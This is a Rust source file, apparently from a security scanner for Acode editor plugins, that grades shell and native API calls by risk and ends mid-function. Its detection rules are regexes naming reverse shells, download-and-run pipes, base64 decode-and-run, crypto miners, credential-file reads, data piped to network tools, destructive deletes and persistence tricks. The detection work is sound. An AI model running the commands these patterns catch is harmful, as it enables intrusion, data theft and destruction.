/// the same rules as the code around it. Findings point at the outer call.
pub fn classify_code_string(ctx: &mut RuleContext<'_>, span: Span, code: &str) {
    const MAX_CODE_DEPTH: u8 = 3;
    if ctx.code_depth >= MAX_CODE_DEPTH || code.trim().is_empty() {
        return;
    }
    // A function body may `return`, which a script can't.
    let source = format!("(function(){{{code}\n}})()");
    let mut inner = RuleContext::new(ctx.file, &source, ctx.plugin_id);
    inner.links = ctx.links;
    inner.entry = ctx.entry;
    inner.code_depth = ctx.code_depth + 1;
    inner.missing_globals = ctx.missing_globals.clone();
    if ctx.stays_in_own_page() {
        inner.own_page = Some(Span::new(0, source.len() as u32));
    }
    crate::js::analyze(&mut inner);
    let RuleContext {
        findings, facts, ..
    } = inner;
    let position = ctx.source_span(span);
    for mut finding in findings {
        // The outer file is already checked for obfuscation as a whole.
        if finding.category != Category::Obfuscation {
            finding.span = Some(position);
            ctx.push(finding);
        }
    }
    ctx.facts.urls.extend(facts.urls);
    ctx.facts.used_links.extend(facts.used_links);
    ctx.facts.required_modules.extend(facts.required_modules);
    ctx.facts.defined_modules.extend(facts.defined_modules);
    ctx.facts.reads_sensitive_data |= facts.reads_sensitive_data;
    ctx.facts.listens_to_keys |= facts.listens_to_keys;
}

fn sink_severity(code: &Arg, call: &Call<'_>, base: Severity) -> Severity {
    if code.remote || call.in_remote_callback {
        Severity::Critical
    } else if code.decoded {
        Severity::High
    } else {
        base
    }
}

/// Bundlers and polyfills use these to find the global object.
fn is_benign_code_literal(code: &str) -> bool {
    let code = code.trim().trim_end_matches(';').trim();
    matches!(
        code,
        "return this" | "this" | "\"use strict\"" | "'use strict'" | "" | "return globalThis"
    ) || code.starts_with("return this")
}

pub fn classify_import(ctx: &mut RuleContext<'_>, span: Span, source: Option<&Arg>) {
    match source.and_then(Arg::text) {
        Some(url) if is_remote_url(url) || url.starts_with("data:") || url.starts_with("blob:") => {
            ctx.add(
                "dynamic.remote_import",
                Severity::Critical,
                Category::DynamicCode,
                Some(span),
                "Imports code from a remote, data:, or blob: URL",
                url,
            )
        }
        Some(_) => {}
        None => ctx.add(
            "dynamic.import_expression",
            Severity::Low,
            Category::DynamicCode,
            Some(span),
            "Imports a module whose path is computed at runtime",
            ctx.snippet(span),
        ),
    }
}

fn classify_executor(ctx: &mut RuleContext<'_>, call: &Call<'_>, method: &str) {
    let span = Some(call.span);
    match method {
        "execute" | "start" | "spawnStream" => {
            // spawnStream takes an argv array; the resolver joins it.
            let command = command_evidence(call.arg(0));
            classify_command_source(ctx, call, call.arg(0), "Executor");
            let assessment = assess_arg(call.arg(0));
            if method == "start" {
                ctx.facts
                    .process_starts
                    .push(assessment.opens_shell || assessment.tier == Tier::Opaque);
            }
            push_shell_exec(ctx, call, method, command, &assessment);
            classify_arg_commands(ctx, call.span, call.arg(0));
        }
        "write" => {
            let input = call.arg_text(1);
            classify_command_source(ctx, call, call.arg(1), "Executor");
            ctx.facts.process_writes.push(PendingWrite {
                span: call.span,
                text: input.map(str::to_string),
                variants: call
                    .arg(1)
                    .map(|arg| arg.variants.clone())
                    .unwrap_or_default(),
                via_helper: call.via_helper,
                user_typed: call.arg(1).and_then(|arg| arg.user_typed.clone()),
            });
            classify_arg_commands(ctx, call.span, call.arg(1));
        }
        "loadLibrary" => ctx.add(
            "shell.load_library",
            Severity::Critical,
            Category::Shell,
            span,
            "Loads a native library into the app process",
            call.arg_text(0).unwrap_or("Executor.loadLibrary(…)"),
        ),
        "killProcess" | "listAllProcesses" | "stopService" | "setProotDebug"
        | "moveToBackground" => ctx.push(
            ctx.finding(
                "shell.process_control",
                Severity::Medium,
                Category::Shell,
                span,
                "Manages terminal processes or the terminal service",
                method,
            )
            .keyed(method),
        ),
        _ => {}
    }
}

fn command_evidence(arg: Option<&Arg>) -> Option<&str> {
    let arg = arg?;
    if arg.user_typed.is_some() {
        return Some("(command typed by the user)");
    }
    arg.text()
}

fn assess_command(command: Option<&str>) -> Assessment {
    command.map_or_else(
        || Assessment::opaque("the whole command is built at runtime"),
        shell::assess,
    )
}

/// The worst grade over every value the command can take.
fn assess_texts(texts: &[&str]) -> Assessment {
    texts
        .iter()
        .map(|text| shell::assess(text))
        .max_by_key(|assessment| assessment.tier)
        .unwrap_or_else(|| assess_command(None))
}

fn assess_arg(arg: Option<&Arg>) -> Assessment {
    if let Some(default) = arg.and_then(|arg| arg.user_typed.as_deref()) {
        return Assessment::typed_by_user(default);
    }
    assess_texts(&arg.map(Arg::command_texts).unwrap_or_default())
}

fn classify_arg_commands(ctx: &mut RuleContext<'_>, span: Span, arg: Option<&Arg>) {
    for text in arg.map(Arg::command_texts).unwrap_or_default() {
        classify_command(ctx, span, text);
    }
}

/// One `shell.exec` finding, graded by what the command runs. Commands the
/// scanner can read in full are Low (read-only) or Medium; only commands it
/// cannot see (built at runtime, `sh -c $x`, piped into a shell) are High.
fn push_shell_exec(
    ctx: &mut RuleContext<'_>,
    call: &Call<'_>,
    method: &str,
    command: Option<&str>,
    assessment: &Assessment,
) {
    push_graded_exec(ctx, call.span, method, command, assessment, call.via_helper);
}

fn push_graded_exec(
    ctx: &mut RuleContext<'_>,
    span: Span,
    method: &str,
    command: Option<&str>,
    assessment: &Assessment,
    via_helper: bool,
) {
    let via = if via_helper {
        "Executor (through a helper function)"
    } else {
        "Executor"
    };
    let message = match assessment.tier {
        Tier::Inspect => format!("Runs read-only shell commands through {via}"),
        Tier::Program => format!("Runs shell commands through {via}"),
        Tier::Opaque => format!(
            "Runs shell commands the scanner cannot fully see through {via}: {}",
            assessment.reason
        ),
    };
    let key = match assessment.tier {
        Tier::Opaque => method.to_string(),
        tier => format!("{method}:{}", tier.key()),
    };
    ctx.push(
        ctx.finding(
            "shell.exec",
            assessment.tier.severity(),
            Category::Shell,
            Some(span),
            message,
            command.unwrap_or("(command built at runtime)"),
        )
        .keyed(key),
    );
}

/// Grades `Executor.write` calls once the whole file is seen: text written to
/// a shell is a command, but text written to a program the plugin started
/// itself (a language server, a kernel driver) is just its input.
pub fn finish_file(ctx: &mut RuleContext<'_>) {
    finish_staged_scripts(ctx);
    let writes = std::mem::take(&mut ctx.facts.process_writes);
    let to_shell =
        ctx.facts.process_starts.is_empty() || ctx.facts.process_starts.iter().any(|shell| *shell);
    for write in writes {
        let text = write.text.as_deref();
        if to_shell {
            let assessment = if let Some(default) = &write.user_typed {
                Assessment::typed_by_user(default)
            } else if write.variants.is_empty() {
                assess_command(text)
            } else {
                assess_texts(
                    &write
                        .variants
                        .iter()
                        .map(String::as_str)
                        .collect::<Vec<_>>(),
                )
            };
            push_graded_exec(
                ctx,
                write.span,
                "write",
                text,
                &assessment,
                write.via_helper,
            );
        } else {
            ctx.push(
                ctx.finding(
                    "shell.exec",
                    Severity::Low,
                    Category::Shell,
                    Some(write.span),
                    "Sends input to a program it started through Executor (not a shell)",
                    text.unwrap_or("(input built at runtime)"),
                )
                .keyed("write:input"),
            );
        }
    }
}

/// A script written to a file and then run with `sh <file>`. When the
/// scanner couldn't read what was written, the file's script-shaped constants
/// are checked as the likely content, and the pair is reported on its own.
fn finish_staged_scripts(ctx: &mut RuleContext<'_>) {
    let staged = std::mem::take(&mut ctx.facts.staged_files);
    let runs = std::mem::take(&mut ctx.facts.run_files);
    let hidden: Vec<(&String, Span)> = staged
        .iter()
        .filter(|(path, known, _)| !known && runs.iter().any(|(run, _)| run == path))
        .map(|(path, _, span)| (path, *span))
        .collect();
    if hidden.is_empty() {
        return;
    }
    for (path, span) in &hidden {
        let run = runs
            .iter()
            .find(|(run, _)| run == *path)
            .map(|(_, span)| ctx.snippet(*span))
            .unwrap_or_default();
        ctx.push(
            ctx.finding(
                "shell.staged_script",
                Severity::High,
                Category::Shell,
                Some(*span),
                "Writes a script it builds at runtime to a file and then runs it, so the scanner can't read the script",
                format!("{path} (run by: {})", shorten(&run, 120)),
            )
            .keyed(path.as_str()),
        );
    }
    for (script, span) in std::mem::take(&mut ctx.facts.script_constants) {
        classify_command_at(ctx, span, &script, 3);
    }
}

fn classify_terminal_module(ctx: &mut RuleContext<'_>, call: &Call<'_>, method: &str) {
    if method != "write" {
        return;
    }
    let data = call.arg_text(1);
    classify_command_source(ctx, call, call.arg(1), "the terminal module");
    // Text typed into a terminal tab the user can see. When none of it is
    // known it is as likely to be log output as a command, so it stays
    // Medium; a runtime command followed by Enter (`${cmd}\n`) is High.
    let mut assessment = assess_arg(call.arg(1));
    if data.is_none() {
        assessment = Assessment {
            tier: Tier::Program,
            reason: "text built at runtime".to_string(),
            opens_shell: false,
        };
    }
    let message = match assessment.tier {
        Tier::Inspect => "Types read-only commands into a terminal tab".to_string(),
        Tier::Program => "Types text or commands into a terminal tab".to_string(),
        Tier::Opaque => format!(
            "Types commands the scanner cannot fully see into a terminal tab: {}",
            assessment.reason
        ),
    };
    ctx.push(
        ctx.finding(
            "shell.exec",
            assessment.tier.severity(),
            Category::Shell,
            Some(call.span),
            message,
            data.unwrap_or("(text built at runtime)"),
        )
        .keyed(format!("terminal.write:{}", assessment.tier.key())),
    );
    classify_arg_commands(ctx, call.span, call.arg(1));
}

/// A command whose text came from the network or a decoder, graded like the
/// same value reaching `eval`. Constant commands inside a fetch callback are
/// not remote, so only commands with runtime parts count there.
fn classify_command_source(
    ctx: &mut RuleContext<'_>,
    call: &Call<'_>,
    command: Option<&Arg>,
    via: &str,
) {
    let Some(command) = command else {
        return;
    };
    let (id, severity, message) =
        if command.remote || (call.in_remote_callback && command.value.is_none()) {
            (
                "shell.remote_command",
                Severity::Critical,
                format!("Runs a shell command downloaded at runtime through {via}"),
            )
        } else if command.decoded {
            (
                "shell.decoded_command",
                Severity::High,
                format!("Runs a decoded/encoded shell command through {via}"),
            )
        } else {
            return;
        };
    let evidence = command
        .text()
        .map(str::to_string)
        .unwrap_or_else(|| ctx.snippet(call.span));
    ctx.add(
        id,
        severity,
        Category::Shell,
        Some(call.span),
        message,
        evidence,
    );
}

fn classify_terminal_env(ctx: &mut RuleContext<'_>, call: &Call<'_>, method: &str) {
    let (severity, message) = match method {
        "uninstall" | "restore" => (
            Severity::High,
            "Removes or replaces the user's terminal environment",
        ),
        "install" | "startAxs" | "stopAxs" | "backup" | "migrateLegacyHome" => (
            Severity::Medium,
            "Installs or controls the terminal environment",
        ),
        _ => return,
    };
    ctx.push(
        ctx.finding(
            "shell.terminal_environment",
            severity,
            Category::Shell,
            Some(call.span),
            message,
            method,
        )
        .keyed(method),
    );
}

struct CommandRule {
    id: &'static str,
    severity: Severity,
    message: &'static str,
    pattern: Regex,
    /// Matches across lines, so a shell script is checked as a whole too.
    multiline: bool,
    /// Drops matches that look alike but are harmless (the regex crate has
    /// no lookahead).
    counts: Option<fn(&regex::Captures<'_>) -> bool>,
}

impl CommandRule {
    fn with_filter(mut self, counts: fn(&regex::Captures<'_>) -> bool) -> Self {
        self.counts = Some(counts);
        self
    }

    fn is_match(&self, command: &str) -> bool {
        match self.counts {
            None => self.pattern.is_match(command),
            Some(counts) => self
                .pattern
                .captures_iter(command)
                .any(|captures| counts(&captures)),
        }
    }
}

const DOWNLOAD_AND_RUN: &str = r"(curl|wget)\b[^\n;&]*\|\s*(sudo\s+)?(ba|z|da|k)?sh\b|(ba|z)?sh\s+(-c\s+)?[\x22']?\$\((curl|wget)[^)\n]*\)?|(ba)?sh\s+<\(\s*(curl|wget)[^)\n]*\)?";

/// Official install scripts, by exact URL. The nvm script must be a release
/// tag: GitHub also serves commits from forks under the original repository.
static KNOWN_INSTALLER: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"^https://(sh\.rustup\.rs/?|raw\.githubusercontent\.com/nvm-sh/nvm/v\d+(\.\d+)*/install\.sh|get\.pnpm\.io/install\.sh|bun\.(sh|com)/install|deno\.land/install\.sh|astral\.sh/uv/install\.sh)$",
    )
    .unwrap()
});

/// curl / wget options that can't change what is downloaded or from where.
static PLAIN_DOWNLOAD_OPTION: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"^(-[sSfLqoO]+-?|-|=https|--(proto|tlsv1\.[23]|silent|show-error|fail|location|quiet)(=https|==https)?)$")
        .unwrap()
});

/// Whether a download-and-run match fetches exactly one known installer and
/// does nothing else with it on the way to the shell.
fn runs_known_installer(matched: &str) -> bool {
    let Some(start) = matched.find("curl").or_else(|| matched.find("wget")) else {
        return false;
    };
    // `curl … | sh`, or the inside of `sh -c "$(curl …)"` / `sh <(curl …)`.
    let download = matched[start + 4..].split(['|', ')']);
    let mut parts = download;
    let command = parts.next().unwrap_or_default();
    // Only the shell itself may follow the pipe.
    if parts.any(|part| {
        !matches!(
            part.trim(),
            "" | "sh" | "bash" | "zsh" | "dash" | "sudo sh" | "sudo bash"
        )
    }) {
        return false;
    }
    let mut urls = 0;
    for word in command.split_whitespace() {
        let word = word.trim_matches(['"', '\'']);
        if KNOWN_INSTALLER.is_match(word) {
            urls += 1;
        } else if !PLAIN_DOWNLOAD_OPTION.is_match(word) {
            return false;
        }
    }
    urls == 1
}

static COMMAND_RULES: LazyLock<Vec<CommandRule>> = LazyLock::new(|| {
    let rule = |id, severity, message, pattern: &str| CommandRule {
        id,
        severity,
        message,
        pattern: Regex::new(&format!("(?i){pattern}")).expect("valid command pattern"),
        multiline: pattern.starts_with("(?s)"),
        counts: None,
    };
    vec![
        rule(
            "download_then_exec",
            Severity::High,
            "Downloads a file and makes it executable",
            r"(?s)\b(curl|wget)\b[^\n]*\s(-o|-O|--output|--output-document)[=\s]*\S+.{0,600}?\bchmod\s+(\+x|[ugoa]+\+[rw]*x|[0-7]*[1357][0-7]{0,2}\b)",
        ),
        rule(
            "untrusted_package_source",
            Severity::Medium,
            "Installs packages from an unverified source (plain-HTTP repository, URL, or git)",
            r"--repository[=\s]+http://|--allow-untrusted|(--index-url|--extra-index-url|\s-i)[=\s]+http://|\b(pip3?|npm|pnpm|yarn)\s+(install|i|add)\b[^\n;&|]*\s(git\+\S+|https?://\S+\.(whl|tar\.gz|tgz|zip)\b)",
        ),
        rule(
            "credential_access",
            Severity::High,
            "Touches SSH keys or stored credentials",
            r"(~|\$HOME|\$\{HOME\}|/root|/home/[^/\s]+)/\.ssh/(id_|authorized_keys)|\.git-credentials|\.netrc\b|\.npmrc\b|\.pypirc\b|\.aws/credentials|\.config/gh/hosts\.yml",
        ),
        rule(
            "file_upload",
            Severity::High,
            "Uploads a local file with curl",
            r#"\bcurl\b[^\n]*(\s-T\s|--upload-file|\s(-d|--data|--data-binary|--data-raw)[=\s]*@|\s-F\s*['"]?[^=\s]+=@)"#,
        ),
        rule(
            "pipe_to_network",
            Severity::High,
            "Pipes environment, history, or file contents to a network tool",
            r"\b(env|printenv|history|cat\s+[^\n|;&]+)\s*\|\s*(curl|wget|nc|ncat|socat)\b",
        ),
        rule(
            "scheduled_persistence",
            Severity::Medium,
            "Schedules commands to run later or at boot",
            r"\bcrontab\b(\s+-[a-z])?|/etc/(init\.d|rc\.local|crontabs|periodic)",
        )
        // `crontab -l` only lists.
        .with_filter(|captures| {
            captures
                .get(1)
                .is_none_or(|flag| !flag.as_str().ends_with('l'))
        }),
        rule(
            "download_and_run",
            Severity::Critical,
            "Downloads a script and pipes it straight into a shell",
            DOWNLOAD_AND_RUN,
        )
        .with_filter(|captures| !runs_known_installer(&captures[0])),
        rule(
            "known_installer",
            Severity::High,
            "Runs the official install script of a well-known tool straight from its site",
            DOWNLOAD_AND_RUN,
        )
        .with_filter(|captures| runs_known_installer(&captures[0])),
        rule(
            "decode_and_run",
            Severity::Critical,
            "Decodes base64 and runs the result",
            r"base64\s+(-d|--decode)[^\n;]*\|\s*(ba|z|da)?sh\b",
        ),
        rule(
            "reverse_shell",
            Severity::Critical,
            "Reverse shell pattern",
            r"/dev/(tcp|udp)/|\bnc(at)?\b[^\n;]*\s-e\s|socat\b[^\n;]*exec:|bash\s+-i\s*>&|mkfifo\b[^\n]*\bnc\b",
        ),
        rule(
            "crypto_miner",
            Severity::Critical,
            "Crypto-miner signature",
            r"\bxmrig\b|stratum\+(tcp|ssl)://|\bminerd\b|cpuminer",
        ),
        rule(
            "destroy_user_data",
            Severity::Critical,
            "Recursively deletes shared storage or the home directory",
            // The folder itself (or everything in it), not a path inside it:
            // `rm -rf ~/` is destructive, `rm -rf ~/.cache/x` is cleanup.
            r#"\brm\s+(-[a-z]*r[a-z]*f|-[a-z]*f[a-z]*r|-r\s+-f|-f\s+-r)\s+(--\s+)?["']?((/sdcard|/storage(/emulated(/0)?)?|/data|/mnt/sdcard|~|\$HOME|\$\{HOME\})/?|/)\*?["']?(\s|$|[;&|)])"#,
        ),
        rule(
            "other_app_data",
            Severity::High,
            "Touches another app's private data directory",
            r"/data/(data|user/\d+)/([a-z0-9_.]*)|\brun-as\b",
        )
        // Acode's own data folder is where the terminal lives.
        .with_filter(|captures| {
            captures
                .get(2)
                .is_none_or(|package| !package.as_str().starts_with("com.foxdebug.acode"))
        }),
        rule(
            "privilege_escalation",
            Severity::High,
            "Tries to get root",
            r"\bsu\s+-c\b|\bsudo\s+-S\b",
        ),
        rule(
            "shell_profile_persistence",
            Severity::Medium,
            "Writes to a shell startup file, so the change persists across sessions",
            // Only writes (`>>`, `tee`), not reads such as `cat /etc/profile`.
            r#"(>>?|\btee\s+(-a\s+)?)\s*["']?[^\s"';&|]*(\.(bashrc|bash_profile|profile|zshrc|ashrc|mkshrc)|/etc/profile(\.d/[^\s"';&|]+)?)["']?(\s|$|[;&|)])"#,
        ),
    ]
});

fn classify_command(ctx: &mut RuleContext<'_>, span: Span, command: &str) {
    classify_command_at(ctx, span, command, 0);
}

fn classify_command_at(ctx: &mut RuleContext<'_>, span: Span, command: &str, depth: u8) {
    classify_command_with(ctx, span, command, |_| true);
    classify_remote_build(ctx, span, command);
    if depth < 3 {
        classify_staging(ctx, span, command, depth);
    }
}

/// `printf %s <base64> | base64 -d …` and `echo <base64> | base64 -d …`.
static BASE64_PIPE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(?:printf\s+(?:'%s'|"%s"|%s)|echo(?:\s+-[ne]+)?)\s+['"]?([A-Za-z0-9+/=…]{8,}|…)['"]?\s*\|\s*base64\s+(?:-d|--decode|-D)\b([^;&|\n]*)"#,
    )
    .unwrap()
});
/// `> /path/file` redirection target.
static REDIRECT_TARGET: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#">>?\s*['"]?([^\s'";&|]+)"#).unwrap());
/// `sh /path/x.sh`, `bash x`, `source x`, `. x`.
static RUN_FILE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?:^|[;&|(]\s*|\s)(?:sh|bash|ash|dash|zsh|source|\.)\s+['"]?(/[^\s'";&|)]+)"#)
        .unwrap()
});

/// Decodes base64 written by a command and grades what it decodes to. Records
/// the file it lands in, so a later `sh <file>` can be tied back to it.
fn classify_staging(ctx: &mut RuleContext<'_>, span: Span, command: &str, depth: u8) {
    for captures in BASE64_PIPE.captures_iter(command) {
        let payload = &captures[1];
        let decoded = (!payload.contains('…'))
            .then(|| {
                base64::engine::general_purpose::STANDARD
                    .decode(payload.trim_end_matches('…'))
                    .ok()
            })
            .flatten()
            .and_then(|bytes| String::from_utf8(bytes).ok());
        if let Some(target) = REDIRECT_TARGET.captures(&captures[2]) {
            ctx.facts
                .staged_files
                .push((target[1].to_string(), decoded.is_some(), span));
        }
        if let Some(script) = decoded {
            ctx.push(
                ctx.finding(
                    "shell.encoded_script",
                    Severity::Medium,
                    Category::Shell,
                    Some(span),
                    "Passes a base64-encoded script through the shell (decoded and checked)",
                    script.clone(),
                )
                .keyed("base64"),
            );
            classify_command_at(ctx, span, &script, depth + 1);
        }
    }
    for captures in RUN_FILE.captures_iter(command) {
        ctx.facts.run_files.push((captures[1].to_string(), span));
    }
}

/// `git clone` / `pip install git+…` / `npm install github:…`: source fetched
/// at runtime and then built or installed.
static GIT_CLONE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\bgit\s+clone\b([^;&|\n]*)").unwrap());
static REMOTE_PACKAGE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"\b(?:pip3?|python3?\s+-m\s+pip|uv\s+pip)\s+install\b[^;&|\n]*?\b(git\+[^\s'";&|]+)|\b(?:npm|pnpm|yarn)\s+(?:i|install|add)\b[^;&|\n]*?\s((?:github:|git\+)[^\s'";&|]+|https://github\.com/[^\s'";&|]+)"#,
    )
    .unwrap()
});
static BUILD_STEP: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?m)(?:^|[;&|]\s*|\s)(?:make|cmake|ninja|meson|cargo\s+(?:build|install)|go\s+(?:build|install)|npm\s+(?:install|ci|run)|pnpm\s+(?:install|run)|yarn(?:\s+install)?|pip3?\s+install\s+(?:-e\s+)?\.|python3?\s+setup\.py|\./configure|\./gradlew|gradle|\./[\w.-]*build[\w.-]*\.sh|sh\s+[\w./-]*build[\w.-]*\.sh)\b",
    )
    .unwrap()
});
static FOR_LIST: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\bfor\s+(\w+)\s+in\s+([^;\n]+?)\s*(?:;|\n)\s*do\b").unwrap());
static PINNED_CHECKOUT: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"\bgit\b[^;&|\n]*\b(?:checkout|reset\s+--hard|switch\s+--detach)\s+[0-9a-f]{7,40}\b",
    )
    .unwrap()
});

fn classify_remote_build(ctx: &mut RuleContext<'_>, span: Span, command: &str) {
    let loops: Vec<(String, Vec<String>)> = FOR_LIST
        .captures_iter(command)
        .map(|captures| {
            (
                captures[1].to_string(),
                captures[2].split_whitespace().map(str::to_string).collect(),
            )
        })
        .collect();
    // `https://github.com/$R` with `for R in a/b c/d` expands to both repos.
    let expand = |source: &str| -> Vec<String> {
        for (var, items) in &loops {
            for form in [format!("${{{var}}}"), format!("${var}")] {
                if source.contains(&form) {
                    return items
                        .iter()
                        .map(|item| source.replace(&form, item))
                        .collect();
                }
            }
        }
        vec![source.to_string()]
    };

    let mut sources = Vec::new();
    let mut pinned = PINNED_CHECKOUT.is_match(command);
    let mut clones = false;
    if BUILD_STEP.is_match(command) {
        for captures in GIT_CLONE.captures_iter(command) {
            let words: Vec<&str> = captures[1]
                .split_whitespace()
                .map(|word| word.trim_matches(['"', '\'']))
                .collect();
            let mut index = 0;
            let mut repo = None;
            while index < words.len() {
                let word = words[index];
                if matches!(word, "-b" | "--branch") {
                    let reference = words.get(index + 1).copied().unwrap_or("");
                    pinned |= !matches!(
                        reference,
                        "" | "main" | "master" | "HEAD" | "trunk" | "develop" | "dev"
                    );
                    index += 2;
                    continue;
                }
                if matches!(
                    word,
                    "--depth" | "-c" | "--config" | "-o" | "--origin" | "--reference"
                ) {
                    index += 2;
                    continue;
                }
                if !word.starts_with('-') {
                    repo = Some(word);
                    break;
                }
                index += 1;
            }
            if let Some(repo) = repo {
                clones = true;
                sources.extend(expand(repo));
            }
        }
    }
    for captures in REMOTE_PACKAGE.captures_iter(command) {
        if let Some(source) = captures.get(1).or_else(|| captures.get(2)) {
            let source = source.as_str();
            // `pkg@<sha>` / `#<sha>` / `@v1.2` pin a package to one version.
            pinned |= source.rsplit(['@', '#']).next().is_some_and(|reference| {
                reference != source && !matches!(reference, "main" | "master" | "HEAD")
            });
            sources.extend(expand(source));
        }
    }
    if sources.is_empty() {
        return;
    }
    sources.sort();
    sources.dedup();
    let (severity, state) = if pinned {
        (Severity::Low, "pinned")
    } else {
        (Severity::Medium, "unpinned")
    };
    let what = if clones {
        "Clones source code at runtime and builds it"
    } else {
        "Installs packages straight from a git repository at runtime"
    };
    let message = if pinned {
        format!("{what} (pinned to a tag or commit)")
    } else {
        format!("{what}: unpinned, so it runs whatever those repositories hold at install time")
    };
    ctx.push(
        ctx.finding(
            "shell.builds_remote_source",
            severity,
            Category::Shell,
            Some(span),
            message,
            format!("{} ({state})", sources.join(", ")),
        )
        .keyed(sources.join(",")),
    );
}

/// A multi-line string with several lines that start with a shell command.
pub fn looks_like_shell_script(text: &str) -> bool {
    const STARTS: &[&str] = &[
        "set ", "export ", "echo ", "cd ", "rm ", "mkdir ", "cp ", "mv ", "chmod ", "apk ", "apt",
        "pkg ", "pip", "npm ", "git ", "curl ", "wget ", "make", "cmake ", "if ", "for ", "done",
        "fi", "case ", "exec ", "sh ", "bash ", "tar ", "sed ", "grep ", "#!",
    ];
    if !text.contains('\n') || text.len() > 64 * 1024 {
        return false;
    }
    text.lines()
        .filter(|line| {
            let line = line.trim_start();
            STARTS.iter().any(|start| line.starts_with(start))
        })
        .count()
        >= 3
}

fn classify_command_with(
    ctx: &mut RuleContext<'_>,
    span: Span,
    command: &str,
    include: impl Fn(&CommandRule) -> bool,
) {
    for rule in COMMAND_RULES.iter().filter(|rule| include(rule)) {
        if rule.is_match(command) {
            ctx.push(
                ctx.finding(
                    "shell.dangerous_command",
                    rule.severity,
                    Category::Shell,
                    Some(span),
                    rule.message,
                    command,
                )
                .keyed(rule.id),
            );
        }
    }
    for url in extract_urls(command) {
        ctx.facts.urls.push(url);
    }
}

/// `.sh` files and `#!` shell scripts shipped in the zip; plugins run them
/// through Executor, so they get the same command checks as JS strings.
pub fn is_shell_script(path: &str, bytes: &[u8]) -> bool {
    matches!(
        crate::archive::extension(path).as_str(),
        "sh" | "bash" | "zsh" | "ash"
    ) || bytes
        .strip_prefix(b"#!")
        .and_then(|rest| rest.split(|byte| *byte == b'\n').next())
        .is_some_and(|shebang| {
            let shebang = String::from_utf8_lossy(shebang);
            ["sh", "bash", "zsh", "ash", "dash"]
                .iter()
                .any(|shell| shebang.split(['/', ' ']).any(|part| part.trim() == *shell))
        })
}

pub fn scan_shell_script(ctx: &mut RuleContext<'_>) {
    let source = ctx.source;
    ctx.add(
        "shell.script_file",
        Severity::Low,
        Category::Shell,
        None,
        "Ships a shell script (it can be run through Executor)",
        format!("{} lines", source.lines().count()),
    );
    let mut start = 0;
    for line in source.split_inclusive('\n') {
        let end = start + line.len();
        let text = line.trim_end();
        if !text.trim_start().starts_with('#') && !text.trim().is_empty() {
            classify_command_with(ctx, Span::new(start as u32, end as u32), text, |rule| {
                !rule.multiline
            });
        }
        start = end;
    }
    classify_command_with(ctx, Span::new(0, 0), source, |rule| rule.multiline);
    classify_remote_build(ctx, Span::new(0, 0), source);
}

fn classify_system(ctx: &mut RuleContext<'_>, call: &Call<'_>, method: &str) {
    use Category::{Filesystem, Native, Network, Tampering};
    let (id, severity, category, message) = match method {
        "requestStorageManager" | "manageAllFiles" => (
            "native.manage_all_files",
            Severity::High,
            Native,
            "Asks for Android all-files access",
        ),
        "requestPermission" | "requestPermissions" => (
            "native.permission_request",
            Severity::Medium,
            Native,
            "Requests Android runtime permissions",
        ),
        "launchApp" => (
            "native.launch_app",
            Severity::Medium,
            Native,
            "Launches another Android app",
        ),
        "setIntentHandler" | "getCordovaIntent" => (
            "native.intent_access",
            Severity::Medium,
            Native,
            "Reads intents sent to Acode",
        ),
        "fileAction" => (
            "native.file_intent",
            Severity::Low,
            Native,
            "Opens a file with another app",
        ),
        "openInBrowser" | "inAppBrowser" => (
            "network.open_browser",
            Severity::Low,
            Network,
            "Opens a URL in a browser",
        ),
        "httpStream" => (
            "network.native_http",
            Severity::Medium,
            Network,
            "Native HTTP request (bypasses the WebView's CORS rules)",
        ),
        "createSymlink" | "setExec" => (
            "filesystem.system_exec_bits",
            Severity::Medium,
            Filesystem,
            "Creates symlinks or marks files executable",
        ),
        "writeText" | "deleteFile" | "copyToUri" | "mkdirs" | "extractAsset" => (
            "filesystem.system_write",
            Severity::Medium,
            Filesystem,
            "Writes or deletes files through the System plugin",
        ),
        "listChildren"
        | "getFilesDir"
        | "getParentPath"
        | "fileExists"
        | "getNativeLibraryPath" => (
            "filesystem.system_read",
            Severity::Low,
            Filesystem,
            "Reads file system metadata through the System plugin",
        ),
        "getRewardStatus" | "redeemReward" => (
            "tampering.rewards",
            Severity::High,
            Tampering,
            "Calls Acode's ad-reward APIs",
        ),
        "getGlobalSetting"
        | "setInputType"
        | "setNativeContextMenuDisabled"
        | "setUiTheme"
        | "setAppIcon"
        | "clearCache" => (
            "native.device_setting",
            Severity::Low,
            Native,
            "Reads or changes app/device settings",
        ),
        "shareText" | "addShortcut" | "pinShortcut" | "pinFileShortcut" | "removeShortcut" => (
            "native.os_integration",
            Severity::Low,
            Native,
            "Uses Android share sheet or shortcuts",
        ),
        _ => return,
    };
    let evidence = call.arg_text(0).unwrap_or("…");
    let key = if id == "native.permission_request" {
        call.arg_value(0).unwrap_or(method).to_string()
    } else {
        method.to_string()
    };
    if id == "network.open_browser" || id == "network.native_http" {
        record_url(ctx, call.arg_text(0));
    }
    ctx.push(
        ctx.finding(
            id,
            severity,
            category,
            Some(call.span),
            message,
            format!("system.{method}({evidence})"),
        )
        .keyed(key),
    );
}

fn classify_sdcard(ctx: &mut RuleContext<'_>, call: &Call<'_>, method: &str) {
    let (id, severity, message) = match method {
        "read" | "listDir" | "stats" | "getPath" | "listStorages" | "exists" => (
            "filesystem.sdcard_read",
            Severity::Low,
            "Reads files through the SDcard plugin",
        ),
        "write" | "createFile" | "createDir" | "copy" | "move" | "rename" | "delete" => (
            "filesystem.sdcard_write",
            Severity::Medium,
            "Writes or deletes files through the SDcard plugin",
        ),
        "getStorageAccessPermission" => (
            "filesystem.storage_access_request",
            Severity::Medium,
            "Asks the user to grant access to a storage folder",
        ),
        "openDocumentFile" | "getImage" | "watchFile" => (
            "filesystem.sdcard_picker",
            Severity::Low,
            "Opens the document picker or watches a file",
        ),
        _ => return,
    };
    if id == "filesystem.sdcard_read" {
        ctx.facts.reads_sensitive_data = true;
    }
    ctx.push(
        ctx.finding(
            id,
            severity,
            Category::Filesystem,
            Some(call.span),
            message,
